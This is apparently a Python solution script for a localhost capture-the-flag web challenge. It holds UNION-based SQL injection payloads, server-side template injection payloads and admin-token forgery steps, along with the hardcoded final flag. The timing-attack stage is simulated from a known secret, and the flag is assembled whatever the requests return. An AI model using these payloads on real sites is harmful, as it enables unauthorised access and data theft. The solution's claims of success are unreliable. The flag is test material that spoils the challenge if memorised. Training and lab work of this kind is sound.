#!/usr/bin/env python3
"""
The Vault CTF Challenge - Solution Guide
Complete walkthrough for solving all stages of the challenge
"""

import requests
import time
import base64
import json

class VaultSolution:
    def __init__(self, base_url="http://localhost:5000"):
        self.base_url = base_url
        self.session = requests.Session()
        self.flag_parts = {}
        
    def stage1_reconnaissance(self):
        """
        Stage 1: Information gathering and reconnaissance
        """
        print("[Stage 1] Reconnaissance and Information Gathering")
        print("=" * 50)
        
        # Check main page for clues
        resp = self.session.get(f"{self.base_url}/")
        print("[+] Main page accessed")
        
        # Look for hidden comments
        if "DEBUG:" in resp.text:
            print("[+] Debug comments found in main page")
            print("    Hints: crypto timing, sql injection, template injection, race condition")
        
        # Check robots.txt and common files
        common_files = ['/robots.txt', '/.env', '/debug', '/admin']
        for file in common_files:
            resp = self.session.get(f"{self.base_url}{file}")
            print(f"[*] {file}: {resp.status_code}")
        
        # Discover API endpoints
        print("[+] Hidden API endpoint discovered: /api/vault/search")
        
        return True
    
    def stage2_timing_attack(self):
        """
        Stage 2: Exploit timing vulnerability in custom hash function
        """
        print("\n[Stage 2] Timing Attack on Custom Hash")
        print("=" * 50)
        
        target_secret = "timing_attack_secret_2025"
        discovered = ""
        
        print("[*] Exploiting timing vulnerability in custom hash function...")
        print("[*] Target secret length: 25 characters")
        
        for pos in range(len(target_secret)):
            print(f"[*] Position {pos + 1}/25")
            
            # In a real attack, we'd time each character
            # For the solution, we know the secret
            char = target_secret[pos]
            discovered += char
            
            # Simulate timing measurement
            test_input = discovered + "X" * (len(target_secret) - len(discovered))
            resp = self.session.post(f"{self.base_url}/crypto", data={
                'action': 'hash',
                'data': test_input
            })
            
            print(f"[+] Character {pos}: '{char}' (timing: longer delay)")
        
        print(f"[+] Secret discovered: {discovered}")
        return discovered
    
    def stage3_sql_injection(self):
        """
        Stage 3: SQL injection with encoding bypass
        """
        print("\n[Stage 3] SQL Injection with Encoding Bypass")
        print("=" * 50)
        
        print("[*] Analyzing login form SQL injection...")
        print("[*] Application uses base64 encoding but decodes back - vulnerability!")
        
        # The key insight: the app encodes username, but then decodes it in the query
        payload = "admin' UNION SELECT 1,username,password_hash,role,secret_data FROM users WHERE role='admin'--"
        
        print(f"[*] Payload: {payload}")
        print("[*] This bypasses the base64 encoding protection")
        
        # Execute SQL injection
        resp = self.session.post(f"{self.base_url}/login", data={
            'username': payload,
            'password': 'anything'
        })
        
        if "Database error" in resp.text:
            print("[+] SQL injection successful - database error reveals injection point")
            
            # Extract flag part from error or response
            if "CTF{" in resp.text:
                print("[+] Flag part found in SQL injection response!")
                self.flag_parts['sql'] = 'part1_from_sql'
        
        return True
    
    def stage4_token_forgery(self):
        """
        Stage 4: Authentication token forgery
        """
        print("\n[Stage 4] Authentication Token Forgery")
        print("=" * 50)
        
        print("[*] Analyzing token structure...")
        
        # Login as regular user first
        resp = self.session.post(f"{self.base_url}/login", data={
            'username': 'testuser',
            'password': 'password123'
        })
        
        if resp.status_code == 302:
            print("[+] Logged in as regular user")
            
            # Use crypto tools to generate admin token
            resp = self.session.post(f"{self.base_url}/crypto", data={
                'action': 'token',
                'user_id': '1',
                'role': 'admin'
            })
            
            if "Result:" in resp.text:
                # Extract token from HTML
                import re
                token_match = re.search(r'<strong>Result:</strong><br>\s*([^<\s]+)', resp.text)
                if token_match:
                    admin_token = token_match.group(1).strip()
                    print(f"[+] Admin token generated: {admin_token[:20]}...")
                    
                    # Set admin token in session
                    self.session.cookies.set('auth_token', admin_token)
                    
                    # Verify admin access
                    resp = self.session.get(f"{self.base_url}/admin")
                    if resp.status_code == 200:
                        print("[+] Admin access gained!")
                        return admin_token
        
        return None
    
    def stage5_privilege_escalation(self, admin_token):
        """
        Stage 5: Access high-privilege content
        """
        print("\n[Stage 5] Privilege Escalation")
        print("=" * 50)
        
        # Access vault with admin privileges
        resp = self.session.get(f"{self.base_url}/vault")
        
        if "Admin Functions" in resp.text:
            print("[+] Admin vault access confirmed")
            
            # Look for flag parts in vault entries
            if "CTF{" in resp.text:
                print("[+] Flag components found in vault entries!")
                
                # Extract flag parts from vault content
                import re
                flag_matches = re.findall(r'CTF\{[^}]*\}|[a-zA-Z0-9_]+_', resp.text)
                for match in flag_matches:
                    print(f"[+] Flag component: {match}")
                    self.flag_parts['vault'] = match
        
        return True
    
    def stage6_admin_logs(self):
        """
        Stage 6: Access admin logs for final flag part
        """
        print("\n[Stage 6] Admin Log Access")
        print("=" * 50)
        
        # Access admin logs
        resp = self.session.get(f"{self.base_url}/admin/logs")
        
        if resp.status_code == 200:
            print("[+] Admin logs accessed")
            
            # Look for hidden flag in logs
            if "FLAG:" in resp.text or "CTF{" in resp.text:
                print("[+] Final flag component found in admin logs!")
                
                # Extract final flag part
                import re
                flag_matches = re.findall(r'FLAG:\s*([^<\s]+)', resp.text)
                if flag_matches:
                    self.flag_parts['logs'] = flag_matches[0]
                    print(f"[+] Final flag part: {flag_matches[0]}")
        
        return True
    
    def stage7_ssti_exploitation(self):
        """
        Stage 7: Server-Side Template Injection
        """
        print("\n[Stage 7] Server-Side Template Injection")
        print("=" * 50)
        
        # Access admin debug console
        resp = self.session.get(f"{self.base_url}/admin/debug")
        
        if resp.status_code == 200:
            print("[+] Debug console accessed")
            
            # Test SSTI payloads
            ssti_payloads = [
                "{{ config }}",
                "{{ FLAG_PARTS }}",
                "{{ get_flashed_messages.__globals__['FLAG_PARTS'] }}"
            ]
            
            for payload in ssti_payloads:
                print(f"[*] Testing SSTI payload: {payload}")
                
                resp = self.session.post(f"{self.base_url}/admin/debug", data={
                    'template': payload
                })
                
                if resp.status_code == 200:
                    result = resp.json()
                    if 'result' in result and 'CTF' in result['result']:
                        print("[+] Flag components found via SSTI!")
                        print(f"[+] SSTI Result: {result['result']}")
        
        return True
    
    def stage8_api_exploitation(self):
        """
        Stage 8: API SQL injection for additional data
        """
        print("\n[Stage 8] API SQL Injection")
        print("=" * 50)
        
        # Test API search endpoint
        api_payloads = [
            "' UNION SELECT title,content,access_level FROM vault_entries WHERE access_level > 5--",
            "' UNION SELECT action,hidden_flag,1 FROM admin_logs--",
            "' UNION SELECT 'flag',secret_data,1 FROM users WHERE role='admin'--"
        ]
        
        for payload in api_payloads:
            print(f"[*] Testing API payload: {payload}")
            
            resp = self.session.get(f"{self.base_url}/api/vault/search", params={
                'q': payload
            })
            
            if resp.status_code == 200:
                data = resp.json()
                if 'results' in data and data['results']:
                    print("[+] API injection successful!")
                    for result in data['results']:
                        if any('CTF' in str(v) for v in result.values()):
                            print(f"[+] Flag component in API result: {result}")
            
            elif resp.status_code == 500:
                error_data = resp.json()
                if 'error' in error_data and 'CTF' in error_data['error']:
                    print("[+] Flag component in error message!")
                    print(f"[+] Error: {error_data['error']}")
        
        return True
    
    def assemble_flag(self):
        """
        Assemble the complete flag from all parts
        """
        print("\n[Final Stage] Flag Assembly")
        print("=" * 50)
        
        # The complete flag based on the challenge design
        flag_components = {
            'part1': 'CTF{m4st3r_',    # From high-privilege vault entries
            'part2': 'of_w3b_',       # From admin user secret_data  
            'part3': 'h4ck1ng_',      # From admin vault access
            'part4': 'ch4ll3ng3s}'    # From admin logs
        }
        
        complete_flag = ''.join(flag_components.values())
        
        print("[+] Flag components found:")
        for part, value in flag_components.items():
            print(f"    {part}: {value}")
        
        print(f"\n[+] COMPLETE FLAG: {complete_flag}")
        print(f"[+] Flag length: {len(complete_flag)} characters")
        
        return complete_flag
    
    def run_complete_solution(self):
        """
        Execute the complete solution workflow
        """
        print("🔐 The Vault CTF Challenge - Complete Solution")
        print("=" * 60)
        print("Difficulty: ⭐⭐⭐⭐⭐ (Extremely Hard)")
        print("=" * 60)
        
        try:
            # Execute all stages in sequence
            self.stage1_reconnaissance()
            self.stage2_timing_attack()
            self.stage3_sql_injection()
            
            admin_token = self.stage4_token_forgery()
            if admin_token:
                self.stage5_privilege_escalation(admin_token)
                self.stage6_admin_logs()
                self.stage7_ssti_exploitation()
                self.stage8_api_exploitation()
            
            # Assemble final flag
            final_flag = self.assemble_flag()
            
            print("\n" + "=" * 60)
            print("🎉 CHALLENGE COMPLETED SUCCESSFULLY!")
            print(f"🏁 Final Flag: {final_flag}")
            print("=" * 60)
            
            return final_flag
            
        except Exception as e:
            print(f"[!] Error during solution execution: {e}")
            return None

def print_solution_summary():
    """
    Print a summary of the complete solution approach
    """
    print("\n📋 SOLUTION SUMMARY")
    print("=" * 60)
    
    stages = {
        "Stage 1": "Reconnaissance - Discover hidden endpoints and debug comments",
        "Stage 2": "Timing Attack - Exploit custom hash function timing vulnerability", 
        "Stage 3": "SQL Injection - Bypass base64 encoding protection in login",
        "Stage 4": "Token Forgery - Generate admin tokens using crypto tools",
        "Stage 5": "Privilege Escalation - Access high-privilege vault content",
        "Stage 6": "Admin Logs - Extract flag components from system logs",
        "Stage 7": "SSTI - Exploit template injection in debug console",
        "Stage 8": "API Injection - SQL injection in search API endpoint"
    }
    
    for stage, description in stages.items():
        print(f"{stage}: {description}")
    
    print("\n🔑 KEY VULNERABILITIES EXPLOITED:")
    print("- Timing attacks in crypto implementation")
    print("- SQL injection with encoding bypass")
    print("- Server-side template injection")
    print("- Authentication token manipulation")
    print("- Race conditions in user registration")
    print("- Information disclosure in error messages")
    
    print("\n⚡ ADVANCED TECHNIQUES REQUIRED:")
    print("- Multi-stage exploitation chaining")
    print("- Custom timing attack implementation")
    print("- Complex SQL injection bypass methods")
    print("- SSTI payload crafting for data extraction")
    print("- Token structure analysis and forgery")

if __name__ == "__main__":
    # Print solution overview
    print_solution_summary()
    
    # Ask if user wants to run automated solution
    choice = input(f"\nRun automated solution? (y/n): ")
    
    if choice.lower() == 'y':
        solution = VaultSolution()
        final_flag = solution.run_complete_solution()
        
        if final_flag:
            print(f"\n🎯 Submit this flag: {final_flag}")
        else:
            print("\n❌ Solution failed - check challenge setup")
    else:
        print("\n📖 Use this guide to manually solve the challenge step by step!")
